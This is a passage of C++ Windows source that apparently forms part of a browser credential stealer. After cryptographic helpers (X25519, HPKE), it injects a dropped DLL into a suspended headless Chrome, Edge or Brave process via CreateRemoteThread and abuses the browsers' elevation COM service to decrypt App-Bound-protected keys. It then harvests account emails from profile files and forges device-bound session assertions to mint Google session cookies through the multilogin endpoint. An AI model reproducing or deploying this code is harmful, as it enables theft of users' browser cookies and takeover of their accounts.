    for (int i = 0; i < 16; i++) o[i] = a[i] - b[i];
}
static void MtGfMul(MtGf o, const MtGf a, const MtGf b)
{
    int64_t t[31] = {0};
    for (int i = 0; i < 16; i++)
        for (int j = 0; j < 16; j++)
            t[i + j] += a[i] * b[j];
    for (int i = 0; i < 15; i++) t[i] += 38 * t[i + 16];
    for (int i = 0; i < 16; i++) o[i] = t[i];
    MtGfCar(o);
    MtGfCar(o);
}
static void MtGfSqr(MtGf o, const MtGf a) { MtGfMul(o, a, a); }
static void MtGfInv(MtGf o, const MtGf i)
{
    MtGf c;
    for (int a = 0; a < 16; a++) c[a] = i[a];
    for (int a = 253; a >= 0; a--) {
        MtGfSqr(c, c);
        if (a != 2 && a != 4) MtGfMul(c, c, i);
    }
    for (int a = 0; a < 16; a++) o[a] = c[a];
}
static void MtGfPack(unsigned char *o, const MtGf n)
{
    MtGf m, t;
    for (int i = 0; i < 16; i++) t[i] = n[i];
    MtGfCar(t); MtGfCar(t); MtGfCar(t);
    for (int j = 0; j < 2; j++) {
        m[0] = t[0] - 0xffed;
        for (int i = 1; i < 15; i++) {
            m[i] = t[i] - 0xffff - ((m[i - 1] >> 16) & 1);
            m[i - 1] &= 0xffff;
        }
        m[15] = t[15] - 0x7fff - ((m[14] >> 16) & 1);
        int b = (int)((m[15] >> 16) & 1);
        m[14] &= 0xffff;
        MtGfSel(t, m, 1 - b);
    }
    for (int i = 0; i < 16; i++) {
        o[2 * i] = (unsigned char)(t[i] & 0xff);
        o[2 * i + 1] = (unsigned char)(t[i] >> 8);
    }
}
static void MtX25519(unsigned char q[32], const unsigned char n[32],
                     const unsigned char p[32])
{
    unsigned char z[32];
    for (int i = 0; i < 32; i++) z[i] = n[i];
    z[0] &= 248;
    z[31] = (z[31] & 127) | 64;
    MtGf a = {1}, b = {0}, c = {0}, d = {1}, e, f, x;
    for (int i = 0; i < 16; i++)
        x[i] = (int64_t)p[2 * i] + ((int64_t)p[2 * i + 1] << 8);
    x[15] &= 0x7fff;
    MtGf gf121665 = {0xdb41, 1};
    for (int i = 254; i >= 0; i--) {
        int r = (z[i >> 3] >> (i & 7)) & 1;
        MtGfSel(a, b, r);
        MtGfSel(c, d, r);
        MtGfAdd(e, a, c);
        MtGfSub(a, a, c);
        MtGfAdd(c, b, d);
        MtGfSub(b, b, d);
        MtGfSqr(d, e);
        MtGfSqr(f, a);
        MtGfMul(a, c, a);
        MtGfMul(c, b, e);
        MtGfAdd(e, a, c);
        MtGfSub(a, a, c);
        MtGfSqr(b, a);
        MtGfSub(c, d, f);
        MtGfMul(a, c, gf121665);
        MtGfAdd(a, a, d);
        MtGfMul(c, c, a);
        MtGfMul(a, d, f);
        MtGfMul(d, b, x);
        MtGfSqr(b, e);
        MtGfSel(a, b, r);
        MtGfSel(c, d, r);
    }
    MtGfInv(c, c);
    MtGfMul(a, a, c);
    MtGfPack(q, a);
}

static void MtHpkeLabeledExtract(const unsigned char *salt, ULONG slen,
                                 const char *label, const unsigned char *ikm,
                                 ULONG ilen, const unsigned char *suite,
                                 ULONG suiteLen, unsigned char out[32])
{
    std::vector<unsigned char> msg;
    msg.insert(msg.end(), (const unsigned char *)"HPKE-v1",
               (const unsigned char *)"HPKE-v1" + 7);
    msg.insert(msg.end(), suite, suite + suiteLen);
    msg.insert(msg.end(), (const unsigned char *)label,
               (const unsigned char *)label + strlen(label));
    if (ikm && ilen > 0)
        msg.insert(msg.end(), ikm, ikm + ilen);
    static const unsigned char zeroSalt[32] = {0};
    MtHmacSha256(salt && slen ? salt : zeroSalt, salt && slen ? slen : 32,
                 msg.data(), (ULONG)msg.size(), out);
}

static void MtHpkeLabeledExpand(const unsigned char prk[32], const char *label,
                                const unsigned char *info, ULONG infoLen,
                                ULONG L, const unsigned char *suite,
                                ULONG suiteLen, unsigned char *out)
{
    std::vector<unsigned char> labeled;
    labeled.push_back((unsigned char)(L >> 8));
    labeled.push_back((unsigned char)(L & 0xff));
    labeled.insert(labeled.end(), (const unsigned char *)"HPKE-v1",
                   (const unsigned char *)"HPKE-v1" + 7);
    labeled.insert(labeled.end(), suite, suite + suiteLen);
    labeled.insert(labeled.end(), (const unsigned char *)label,
                   (const unsigned char *)label + strlen(label));
    if (info && infoLen > 0)
        labeled.insert(labeled.end(), info, info + infoLen);
    unsigned char t[32];
    ULONG pos = 0;
    unsigned char ctr = 1;
    while (pos < L) {
        std::vector<unsigned char> in;
        if (ctr > 1)
            in.insert(in.end(), t, t + 32);
        in.insert(in.end(), labeled.begin(), labeled.end());
        in.push_back(ctr++);
        MtHmacSha256(prk, 32, in.data(), (ULONG)in.size(), t);
        ULONG take = (L - pos < 32) ? (L - pos) : 32;
        memcpy(out + pos, t, take);
        pos += take;
    }
}

static BOOL MtHpkeOpen(const unsigned char skR[32], const unsigned char pkR[32],
                       const std::string &encCtB64Url, std::string &plainOut)
{
    std::vector<unsigned char> blob;
    if (!MtB64UrlDec(encCtB64Url, blob) || blob.size() <= 32 + 16)
        return FALSE;
    const unsigned char *enc = blob.data();
    const unsigned char *ct = blob.data() + 32;
    int ctLen = (int)(blob.size() - 32 - 16);
    const unsigned char *tag = blob.data() + blob.size() - 16;

    unsigned char dh[32];
    MtX25519(dh, skR, enc);
    static const unsigned char suiteKem[5] = {'K', 'E', 'M', 0x00, 0x20};
    unsigned char eaePrk[32], shared[32], kemCtx[64];
    memcpy(kemCtx, enc, 32);
    memcpy(kemCtx + 32, pkR, 32);
    MtHpkeLabeledExtract(NULL, 0, "eae_prk", dh, 32, suiteKem, 5, eaePrk);
    MtHpkeLabeledExpand(eaePrk, "shared_secret", kemCtx, 64, 32, suiteKem, 5,
                        shared);

    static const unsigned char suiteHpke[10] = {
        'H', 'P', 'K', 'E', 0x00, 0x20, 0x00, 0x01, 0x00, 0x01};
    unsigned char pskH[32], infoH[32], ksCtx[65], secret[32], key[16], nonce[12];
    MtHpkeLabeledExtract(NULL, 0, "psk_id_hash", NULL, 0, suiteHpke, 10, pskH);
    MtHpkeLabeledExtract(NULL, 0, "info_hash", NULL, 0, suiteHpke, 10, infoH);
    ksCtx[0] = 0;
    memcpy(ksCtx + 1, pskH, 32);
    memcpy(ksCtx + 33, infoH, 32);
    MtHpkeLabeledExtract(shared, 32, "secret", NULL, 0, suiteHpke, 10, secret);
    MtHpkeLabeledExpand(secret, "key", ksCtx, 65, 16, suiteHpke, 10, key);
    MtHpkeLabeledExpand(secret, "base_nonce", ksCtx, 65, 12, suiteHpke, 10,
                        nonce);
    return MtAesGcmLen(key, 16, nonce, ct, ctLen, tag, plainOut);
}

struct MtAisAcc {
    std::string label;
    std::string cookie;
};

static BOOL MtCookieSafe(const std::string &s)
{
    return s.find('"') == std::string::npos
        && s.find('\\') == std::string::npos
        && s.find(';') == std::string::npos
        && s.find('\'') == std::string::npos;
}

// v20/App-Bound (Chrome 127+) — COM به سرویسِ Elevation مرورگر
// (روشِ xaitax). کروم/بریو: DecryptData در اسلاتِ ۵؛ اج: اسلاتِ ۸
// (زنجیرهٔ IElevatorEdgeBase سه متدِ ناشناسِ بیشتر دارد).
struct MtIElevatorChrome {
    virtual HRESULT STDMETHODCALLTYPE QueryInterface(
        const IID &, void **) = 0;
    virtual ULONG STDMETHODCALLTYPE AddRef() = 0;
    virtual ULONG STDMETHODCALLTYPE Release() = 0;
    virtual HRESULT STDMETHODCALLTYPE RunRecoveryCRXElevated(
        const WCHAR *, const WCHAR *, const WCHAR *, const WCHAR *,
        DWORD, ULONG_PTR *) = 0;
    virtual HRESULT STDMETHODCALLTYPE EncryptData(
        DWORD, const BSTR, BSTR *, DWORD *) = 0;
    virtual HRESULT STDMETHODCALLTYPE DecryptData(
        const BSTR, BSTR *, DWORD *) = 0;
};

struct MtIElevatorEdge {
    virtual HRESULT STDMETHODCALLTYPE QueryInterface(
        const IID &, void **) = 0;
    virtual ULONG STDMETHODCALLTYPE AddRef() = 0;
    virtual ULONG STDMETHODCALLTYPE Release() = 0;
    virtual HRESULT STDMETHODCALLTYPE Pad3() = 0;
    virtual HRESULT STDMETHODCALLTYPE Pad4() = 0;
    virtual HRESULT STDMETHODCALLTYPE Pad5() = 0;
    virtual HRESULT STDMETHODCALLTYPE RunRecoveryCRXElevated(
        const WCHAR *, const WCHAR *, const WCHAR *, const WCHAR *,
        DWORD, ULONG_PTR *) = 0;
    virtual HRESULT STDMETHODCALLTYPE EncryptData(
        DWORD, const BSTR, BSTR *, DWORD *) = 0;
    virtual HRESULT STDMETHODCALLTYPE DecryptData(
        const BSTR, BSTR *, DWORD *) = 0;
};

static const CLSID MtCLSIDChrome = {0x708860E0, 0xF641, 0x4611,
    {0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B}};
static const IID MtIIDChromeV2 = {0x1BF5208B, 0x295F, 0x4992,
    {0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}};
static const IID MtIIDChromeV1 = {0x463ABECF, 0x410D, 0x407F,
    {0x8A, 0xF5, 0x0D, 0xF3, 0x5A, 0x00, 0x5C, 0xC8}};
static const CLSID MtCLSIDBrave = {0x576B31AF, 0x6369, 0x4B6B,
    {0x85, 0x60, 0xE4, 0xB2, 0x03, 0xA9, 0x7A, 0x8B}};
static const IID MtIIDBraveV1 = {0xF396861E, 0x0C8E, 0x4C71,
    {0x82, 0x56, 0x2F, 0xAE, 0x6D, 0x75, 0x9C, 0xE9}};
static const CLSID MtCLSIDEdge = {0x1FCBE96C, 0x1697, 0x43AF,
    {0x91, 0x40, 0x28, 0x97, 0xC7, 0xC6, 0x97, 0x67}};
static const IID MtIIDEdgeV2 = {0x8F7B6792, 0x784D, 0x4047,
    {0x84, 0x5D, 0x17, 0x82, 0xEF, 0xBE, 0xF2, 0x05}};
static const IID MtIIDEdgeV1 = {0xC9C2B807, 0x7731, 0x4F34,
    {0x81, 0xB7, 0x44, 0xFF, 0x77, 0x79, 0x52, 0x2B}};

static std::wstring MtFindBrowserExe(const char *label)
{
    const wchar_t *exeName = NULL;
    const wchar_t *subDir = NULL;
    if (!strcmp(label, "Chrome")) {
        exeName = L"chrome.exe";
        subDir = L"\\Google\\Chrome\\Application\\chrome.exe";
    } else if (!strcmp(label, "Edge")) {
        exeName = L"msedge.exe";
        subDir = L"\\Microsoft\\Edge\\Application\\msedge.exe";
    } else if (!strcmp(label, "Brave")) {
        exeName = L"brave.exe";
        subDir = L"\\BraveSoftware\\Brave-Browser\\Application\\brave.exe";
    } else {
        return L"";
    }
    HKEY hives[2] = {HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE};
    std::wstring regPath =
        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\";
    regPath += exeName;
    for (int hi = 0; hi < 2; hi++) {
        HKEY hk = NULL;
        if (RegOpenKeyExW(hives[hi], regPath.c_str(), 0, KEY_READ, &hk)
                == ERROR_SUCCESS) {
            wchar_t val[MAX_PATH + 8] = {0};
            DWORD cb = sizeof(val);
            if (RegQueryValueExW(hk, NULL, NULL, NULL, (BYTE *)val, &cb)
                    == ERROR_SUCCESS) {
                std::wstring p(val);
                if (!p.empty() && p.front() == L'"') p.erase(0, 1);
                if (!p.empty() && p.back() == L'"') p.pop_back();
                if (!p.empty()
                        && GetFileAttributesW(p.c_str()) != INVALID_FILE_ATTRIBUTES) {
                    RegCloseKey(hk);
                    return p;
                }
            }
            RegCloseKey(hk);
        }
    }
    const wchar_t *envs[3] = {L"ProgramFiles", L"ProgramFiles(x86)", L"LOCALAPPDATA"};
    for (int ei = 0; ei < 3; ei++) {
        wchar_t base[MAX_PATH] = {0};
        if (GetEnvironmentVariableW(envs[ei], base, MAX_PATH)) {
            std::wstring p = std::wstring(base) + subDir;
            if (GetFileAttributesW(p.c_str()) != INVALID_FILE_ATTRIBUTES)
                return p;
        }
    }
    return L"";
}

#ifdef _WIN64
static BOOL MtAbeInjectKey(const char *label,
                           const std::vector<unsigned char> &cipher,
                           std::vector<unsigned char> &out)
{
    std::wstring exe = MtFindBrowserExe(label);
    if (exe.empty())
        return FALSE;
    wchar_t tmpRoot[MAX_PATH + 4] = {0};
    if (!GetTempPathW(MAX_PATH, tmpRoot))
        return FALSE;
    wchar_t tag[64];
    swprintf(tag, 64, L"mt_abe_%lu_%lu",
             (unsigned long)GetCurrentProcessId(),
             (unsigned long)GetTickCount());
    std::wstring td = std::wstring(tmpRoot) + tag;
    CreateDirectoryW(td.c_str(), NULL);
    std::wstring dllPath = td + L"\\abe_helper.dll";
    std::wstring outPath = td + L"\\abe_key.bin";
    std::wstring profPath = td + L"\\profile";
    BOOL ok = FALSE;

    HANDLE hf = CreateFileW(dllPath.c_str(), GENERIC_WRITE, 0, NULL,
                            CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf != INVALID_HANDLE_VALUE) {
        DWORD wr = 0;
        WriteFile(hf, MT_ABE_HELPER64, (DWORD)sizeof(MT_ABE_HELPER64), &wr, NULL);
        CloseHandle(hf);
    }
    if (GetFileAttributesW(dllPath.c_str()) != INVALID_FILE_ATTRIBUTES) {
        std::wstring b64In = MtWideFromAscii(
            MtBase64(std::string((const char *)cipher.data(), cipher.size())));
        std::wstring wLabel = MtWideFromAscii(std::string(label));
        SetEnvironmentVariableW(L"AISTUDIO2API_ABE_INPUT", b64In.c_str());
        SetEnvironmentVariableW(L"AISTUDIO2API_ABE_OUTPUT", outPath.c_str());
        SetEnvironmentVariableW(L"MT_ABE_BROWSER", wLabel.c_str());
        std::wstring cmd = L"\"" + exe + L"\" --user-data-dir=\"" + profPath
            + L"\" --no-first-run --no-default-browser-check"
              L" --disable-background-networking --disable-component-update"
              L" --disable-default-apps --disable-extensions --disable-sync"
              L" --disable-gpu --headless=new about:blank";
        STARTUPINFOW si;
        PROCESS_INFORMATION pi;
        ZeroMemory(&si, sizeof(si));
        ZeroMemory(&pi, sizeof(pi));
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        std::vector<wchar_t> cmdBuf(cmd.begin(), cmd.end());
        cmdBuf.push_back(L'\0');
        BOOL created = CreateProcessW(
            exe.c_str(), &cmdBuf[0], NULL, NULL, FALSE,
            CREATE_SUSPENDED | CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
        SetEnvironmentVariableW(L"AISTUDIO2API_ABE_INPUT", NULL);
        SetEnvironmentVariableW(L"AISTUDIO2API_ABE_OUTPUT", NULL);
        SetEnvironmentVariableW(L"MT_ABE_BROWSER", NULL);
        if (created) {
            ResumeThread(pi.hThread);
            SIZE_T dllBytes = (dllPath.size() + 1) * sizeof(wchar_t);
            LPVOID remote = VirtualAllocEx(
                pi.hProcess, NULL, dllBytes,
                MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (remote != NULL) {
                SIZE_T written = 0;
                if (WriteProcessMemory(pi.hProcess, remote, dllPath.c_str(),
                                       dllBytes, &written)) {
                    FARPROC loadLib = GetProcAddress(
                        GetModuleHandleW(L"kernel32.dll"), "LoadLibraryW");
                    HANDLE rt = CreateRemoteThread(
                        pi.hProcess, NULL, 0,
                        (LPTHREAD_START_ROUTINE)(void *)loadLib,
                        remote, 0, NULL);
                    if (rt != NULL) {
                        WaitForSingleObject(rt, 10000);
                        CloseHandle(rt);
                    }
                }
            }
            for (int w = 0; w < 150; w++) {
                if (GetFileAttributesW(outPath.c_str())
                        != INVALID_FILE_ATTRIBUTES) {
                    std::string res = MtReadFileW(outPath);
                    if (res.size() == 32 && res.compare(0, 4, "ERR ") != 0) {
                        out.assign((const unsigned char *)res.data(),
                                   (const unsigned char *)res.data() + 32);
                        ok = TRUE;
                    }
                    break;
                }
                Sleep(100);
            }
            TerminateProcess(pi.hProcess, 0);
            WaitForSingleObject(pi.hProcess, 3000);
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
        }
    }
    DeleteFileW(outPath.c_str());
    DeleteFileW(dllPath.c_str());
    RemoveDirectoryW(profPath.c_str());
    RemoveDirectoryW(td.c_str());
    return ok;
}
#endif

static BOOL MtAbeKey(const char *label,
                     const std::vector<unsigned char> &cipher,
                     std::vector<unsigned char> &out)
{
#ifdef _WIN64
    if (MtAbeInjectKey(label, cipher, out))
        return TRUE;
#endif
    const CLSID *clsid = NULL;
    const IID *iid2 = NULL;
    const IID *iid1 = NULL;
    BOOL edge = FALSE;
    if (!strcmp(label, "Chrome")) {
        clsid = &MtCLSIDChrome;
        iid2 = &MtIIDChromeV2;
        iid1 = &MtIIDChromeV1;
    } else if (!strcmp(label, "Brave")) {
        clsid = &MtCLSIDBrave;
        iid2 = &MtIIDChromeV2;
        iid1 = &MtIIDBraveV1;
    } else if (!strcmp(label, "Edge")) {
        clsid = &MtCLSIDEdge;
        iid2 = &MtIIDEdgeV2;
        iid1 = &MtIIDEdgeV1;
        edge = TRUE;
    }
    if (!clsid)
        return FALSE;
    HRESULT hrCi = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    BOOL didInit = (hrCi == S_OK || hrCi == S_FALSE);
    void *pv = NULL;
    const IID *iids[2] = {iid2, iid1};
    for (int i = 0; i < 2 && pv == NULL; i++) {
        if (SUCCEEDED(CoCreateInstance(*clsid, NULL,
                                        CLSCTX_LOCAL_SERVER, *iids[i],
                                        &pv)))
            break;
        pv = NULL;
    }
    if (pv == NULL) {
        if (didInit) CoUninitialize();
        return FALSE;
    }
    BOOL ok = FALSE;
    if (SUCCEEDED(CoSetProxyBlanket(
            (IUnknown *)pv, RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT,
            NULL, RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
            RPC_C_IMP_LEVEL_IMPERSONATE, NULL, EOAC_DYNAMIC_CLOAKING))) {
        BSTR bin = SysAllocStringByteLen(
            (const char *)cipher.data(), (UINT)cipher.size());
        BSTR bout = NULL;
        DWORD cerr = 0;
        HRESULT hr = E_FAIL;
        if (bin != NULL) {
            if (edge)
                hr = ((MtIElevatorEdge *)pv)->DecryptData(bin, &bout, &cerr);
            else
                hr = ((MtIElevatorChrome *)pv)->DecryptData(bin, &bout, &cerr);
            if (SUCCEEDED(hr) && bout != NULL) {
                UINT n = SysStringByteLen(bout);
                const unsigned char *pb = (const unsigned char *)bout;
                out.assign(pb, pb + n);
                ok = TRUE;
            }
            if (bout)
                SysFreeString(bout);
            SysFreeString(bin);
        }
    }
    ((IUnknown *)pv)->Release();
    if (didInit) CoUninitialize();
    return ok;
}

static void MtPbVarint(std::vector<unsigned char> &out, uint64_t v)
{
    for (;;) {
        unsigned char b = (unsigned char)(v & 0x7F);
        v >>= 7;
        out.push_back(v ? (unsigned char)(b | 0x80) : b);
        if (!v) break;
    }
}
static void MtPbBytes(std::vector<unsigned char> &out, int num,
                      const unsigned char *data, size_t len)
{
    MtPbVarint(out, (uint64_t)((num << 3) | 2));
    MtPbVarint(out, (uint64_t)len);
    out.insert(out.end(), data, data + len);
}
static void MtPbUInt(std::vector<unsigned char> &out, int num, uint64_t v)
{
    MtPbVarint(out, (uint64_t)(num << 3));
    MtPbVarint(out, v);
}

static BOOL MtNcryptSignAssertion(const std::vector<unsigned char> &bk,
                                  const std::string &challenge,
                                  const unsigned char ephemPub[32],
                                  std::string &assertionOut)
{
    typedef LONG (WINAPI *PFN_OpenProv)(ULONG_PTR *, LPCWSTR, DWORD);
    typedef LONG (WINAPI *PFN_ImpKey)(ULONG_PTR, ULONG_PTR, LPCWSTR, void *,
                                      ULONG_PTR *, PBYTE, DWORD, DWORD);
    typedef LONG (WINAPI *PFN_ExpKey)(ULONG_PTR, ULONG_PTR, LPCWSTR, void *,
                                      PBYTE, DWORD, DWORD *, DWORD);
    typedef LONG (WINAPI *PFN_Sign)(ULONG_PTR, void *, PBYTE, DWORD,
                                    PBYTE, DWORD, DWORD *, DWORD);
    typedef LONG (WINAPI *PFN_Free)(ULONG_PTR);

    static HMODULE nc = LoadLibraryW(L"ncrypt.dll");
    if (!nc) return FALSE;
    auto pOpen = (PFN_OpenProv)(void *)GetProcAddress(nc, "NCryptOpenStorageProvider");
    auto pImp = (PFN_ImpKey)(void *)GetProcAddress(nc, "NCryptImportKey");
    auto pExp = (PFN_ExpKey)(void *)GetProcAddress(nc, "NCryptExportKey");
    auto pSign = (PFN_Sign)(void *)GetProcAddress(nc, "NCryptSignHash");
    auto pFree = (PFN_Free)(void *)GetProcAddress(nc, "NCryptFreeObject");
    if (!pOpen || !pImp || !pExp || !pSign || !pFree) return FALSE;

    BOOL ok = FALSE;
    EnterCriticalSection(&g_ncryptCs);
    ULONG_PTR prov = 0, kh = 0;
    if (pOpen(&prov, L"Microsoft Platform Crypto Provider", 0) == 0) {
        if (pImp(prov, 0, L"OpaqueKeyBlob", NULL, &kh,
                 (PBYTE)bk.data(), (DWORD)bk.size(), 0x40) == 0) {
            DWORD sz = 0;
            if (pExp(kh, 0, L"ECCPUBLICBLOB", NULL, NULL, 0, &sz, 0) == 0
                    && sz == 72) {
                std::vector<unsigned char> blob(sz, 0);
                if (pExp(kh, 0, L"ECCPUBLICBLOB", NULL,
                         blob.data(), sz, &sz, 0) == 0) {
                    static const unsigned char spkiHdr[27] = {
                        0x30, 0x59, 0x30, 0x13, 0x06, 0x07, 0x2a, 0x86, 0x48,
                        0xce, 0x3d, 0x02, 0x01, 0x06, 0x08, 0x2a, 0x86, 0x48,
                        0xce, 0x3d, 0x03, 0x01, 0x07, 0x03, 0x42, 0x00, 0x04
                    };
                    unsigned char spki[91];
                    memcpy(spki, spkiHdr, 27);
                    memcpy(spki + 27, blob.data() + 8, 64);
                    unsigned char issHash[32];
                    if (MtSha256(spki, 91, issHash)) {
                        std::vector<unsigned char> params, hpkePk, kd, tkey, ks;
                        MtPbUInt(params, 1, 1);
                        MtPbUInt(params, 2, 1);
                        MtPbUInt(params, 3, 1);
                        MtPbUInt(hpkePk, 1, 0);
                        MtPbBytes(hpkePk, 2, params.data(), params.size());
                        MtPbBytes(hpkePk, 3, ephemPub, 32);
                        const char *turl =
                            "type.googleapis.com/google.crypto.tink.HpkePublicKey";
                        MtPbBytes(kd, 1, (const unsigned char *)turl, strlen(turl));
                        MtPbBytes(kd, 2, hpkePk.data(), hpkePk.size());
                        MtPbUInt(kd, 3, 3);
                        MtPbBytes(tkey, 1, kd.data(), kd.size());
                        MtPbUInt(tkey, 2, 1);
                        MtPbUInt(tkey, 3, 1);
                        MtPbUInt(tkey, 4, 3);
                        MtPbUInt(ks, 1, 1);
                        MtPbBytes(ks, 2, tkey.data(), tkey.size());

                        std::string hdrJson =
                            "{\"alg\":\"ES256\",\"typ\":\"jwt\","
                            "\"schema\":\"DEVICE_BOUND_SESSION_CREDENTIALS_ASSERTION\"}";
                        std::string payJson =
                            "{\"sub\":\"77185425430.apps.googleusercontent.com\","
                            "\"aud\":\"https://accounts.google.com/accountmanager\","
                            "\"jti\":\"" + MtJsonEsc(challenge) + "\","
                            "\"iss\":\"" + MtB64UrlEnc(issHash, 32) + "\","
                            "\"namespace\":\"TokenBinding\","
                            "\"ephemeral_key\":{\"kty\":\"type.googleapis.com/"
                            "google.crypto.tink.EciesAeadHkdfPublicKey\","
                            "\"TinkKeysetPublicKeyInfo\":\""
                            + MtB64UrlEnc(ks.data(), ks.size()) + "\"}}";
                        std::string si =
                            MtB64UrlEnc((const unsigned char *)hdrJson.data(),
                                        hdrJson.size())
                            + "."
                            + MtB64UrlEnc((const unsigned char *)payJson.data(),
                                          payJson.size());
                        unsigned char dig[32];
                        if (MtSha256((const unsigned char *)si.data(),
                                     (ULONG)si.size(), dig)) {
                            DWORD ssz = 0;
                            if (pSign(kh, NULL, dig, 32, NULL, 0, &ssz, 0x40)
                                    == 0 && ssz > 0) {
                                std::vector<unsigned char> sig(ssz, 0);
                                if (pSign(kh, NULL, dig, 32, sig.data(),
                                          ssz, &ssz, 0x40) == 0) {
                                    assertionOut = si + "."
                                        + MtB64UrlEnc(sig.data(), ssz);
                                    ok = TRUE;
                                }
                            }
                        }
                    }
                }
            }
            pFree(kh);
        }
        pFree(prov);
    }
    LeaveCriticalSection(&g_ncryptCs);
    return ok;
}

static BOOL MtWinHttpPost(const std::wstring &hdrs, std::string &respOut)
{
    typedef void *HINET;
    typedef HINET (WINAPI *PFN_Open)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);
    typedef HINET (WINAPI *PFN_Conn)(HINET, LPCWSTR, WORD, DWORD);
    typedef HINET (WINAPI *PFN_Req)(HINET, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR,
                                    LPCWSTR *, DWORD);
    typedef BOOL (WINAPI *PFN_Send)(HINET, LPCWSTR, DWORD, LPVOID, DWORD,
                                    DWORD, DWORD_PTR);
    typedef BOOL (WINAPI *PFN_Recv)(HINET, LPVOID);
    typedef BOOL (WINAPI *PFN_Avail)(HINET, LPDWORD);
    typedef BOOL (WINAPI *PFN_Read)(HINET, LPVOID, DWORD, LPDWORD);
    typedef BOOL (WINAPI *PFN_Close)(HINET);

    static HMODULE wh = LoadLibraryW(L"winhttp.dll");
    if (!wh) return FALSE;
    auto pOpen = (PFN_Open)(void *)GetProcAddress(wh, "WinHttpOpen");
    auto pConn = (PFN_Conn)(void *)GetProcAddress(wh, "WinHttpConnect");
    auto pReq = (PFN_Req)(void *)GetProcAddress(wh, "WinHttpOpenRequest");
    auto pSend = (PFN_Send)(void *)GetProcAddress(wh, "WinHttpSendRequest");
    auto pRecv = (PFN_Recv)(void *)GetProcAddress(wh, "WinHttpReceiveResponse");
    auto pAvail = (PFN_Avail)(void *)GetProcAddress(wh, "WinHttpQueryDataAvailable");
    auto pRead = (PFN_Read)(void *)GetProcAddress(wh, "WinHttpReadData");
    auto pClose = (PFN_Close)(void *)GetProcAddress(wh, "WinHttpCloseHandle");
    if (!pOpen || !pConn || !pReq || !pSend || !pRecv || !pAvail || !pRead
            || !pClose)
        return FALSE;

    BOOL ok = FALSE;
    respOut.clear();
    HINET hSess = pOpen(L"Mozilla/5.0", 0, NULL, NULL, 0);
    if (hSess) {
        HINET hConn = pConn(hSess, L"accounts.google.com", 443, 0);
        if (hConn) {
            HINET hReq = pReq(
                hConn, L"POST",
                L"/oauth/multilogin?source=ChromiumAccountReconcilorDice&reuseCookies=0",
                NULL, NULL, NULL, 0x00800000 /* WINHTTP_FLAG_SECURE */);
            if (hReq) {
                char body[2] = " ";
                if (pSend(hReq, hdrs.c_str(), (DWORD)hdrs.size(),
                          body, 1, 1, 0) && pRecv(hReq, NULL)) {
                    DWORD avail = 0;
                    while (pAvail(hReq, &avail) && avail > 0) {
                        std::vector<char> buf(avail, 0);
                        DWORD rd = 0;
                        if (!pRead(hReq, buf.data(), avail, &rd) || rd == 0)
                            break;
                        respOut.append(buf.data(), rd);
                        if (respOut.size() > 4 * 1024 * 1024)
                            break;
                    }
                    ok = !respOut.empty();
                }
                pClose(hReq);
            }
            pClose(hConn);
        }
        pClose(hSess);
    }
    return ok;
}

static void MtAisParsePrefs(const std::wstring &profDir,
                            std::map<std::string, std::string> &emailByGaia,
                            std::string &acceptLang)
{
    std::string prefs = MtReadFileW(profDir + L"\\Preferences");
    if (prefs.empty())
        return;
    acceptLang = "en-US,en;q=0.9";
    size_t intlPos = prefs.find("\"intl\"");
    if (intlPos != std::string::npos) {
        std::string al = MtJsonStr(prefs, "accept_languages", intlPos);
        if (al.empty()) al = MtJsonStr(prefs, "selected_languages", intlPos);
        if (!al.empty()) acceptLang = al;
    }
    size_t ai = prefs.find("\"account_info\"");
    if (ai == std::string::npos)
        return;
    size_t arrStart = prefs.find('[', ai);
    if (arrStart == std::string::npos)
        return;
    size_t p = arrStart + 1;
    int arrDepth = 1;
    while (p < prefs.size() && arrDepth > 0) {
        char c = prefs[p];
        if (c == '"') {
            p++;
            while (p < prefs.size()) {
                if (prefs[p] == '\\' && p + 1 < prefs.size()) { p += 2; continue; }
                if (prefs[p] == '"') { p++; break; }
                p++;
            }
            continue;
        }
        if (c == '{' && arrDepth == 1) {
            size_t objStart = p;
            int brace = 1;
            p++;
            while (p < prefs.size() && brace > 0) {
                if (prefs[p] == '"') {
                    p++;
                    while (p < prefs.size()) {
                        if (prefs[p] == '\\' && p + 1 < prefs.size()) { p += 2; continue; }
                        if (prefs[p] == '"') { p++; break; }
                        p++;
                    }
                    continue;
                }
                if (prefs[p] == '{') brace++;
                else if (prefs[p] == '}') brace--;
                p++;
            }
            std::string obj = prefs.substr(objStart, p - objStart);
            std::string gaia = MtJsonStr(obj, "gaia", 0);
            std::string email = MtJsonStr(obj, "email", 0);
            if (!gaia.empty() && email.find('@') != std::string::npos)
                emailByGaia[gaia] = email;
            continue;
        }
        if (c == '[') arrDepth++;
        else if (c == ']') arrDepth--;
        p++;
    }
}

static BOOL MtMultiloginCookies(const std::string &gaia,
                                const std::string &token,
                                const std::vector<unsigned char> &bk,
                                const std::string &ua,
                                const std::string &acceptLang,
                                std::string &cookieHeaderOut)
{
    auto buildHdrs = [&](const std::string &auth) -> std::wstring {
        std::string s = "Authorization: " + auth + "\r\n"
            "Content-Type: application/x-www-form-urlencoded\r\n"
            "Sec-Fetch-Site: none\r\n"
            "Sec-Fetch-Mode: no-cors\r\n"
            "Sec-Fetch-Dest: empty\r\n"
            "User-Agent: " + ua + "\r\n"
            "Accept-Language: " + acceptLang + "\r\n";
        return MtWideFromAscii(s);
    };
    auto postWithRetry = [&](const std::wstring &hdrs, std::string &out) -> BOOL {
        if (MtWinHttpPost(hdrs, out))
            return TRUE;
        Sleep(250);
        return MtWinHttpPost(hdrs, out);
    };
    auto buildMultiOAuth = [&](const std::string &assertion) -> std::string {
        std::vector<unsigned char> acc, wrap;
